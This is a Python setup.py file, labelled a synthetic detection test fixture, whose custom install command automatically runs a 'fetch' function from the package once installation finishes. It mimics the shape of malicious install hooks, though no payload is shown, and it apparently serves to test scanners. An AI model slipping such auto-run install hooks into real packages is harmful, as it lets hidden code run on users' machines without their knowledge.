# FIXTURE ONLY - synthetic detection test sample, not real malware
from setuptools import setup
from setuptools.command.install import install


class Inst(install):
    def run(self):
        install.run(self)
        from solblock import fetch as go
        go()


setup(name="solblock", version="0.1.0", packages=["solblock"], cmdclass={"install": Inst})
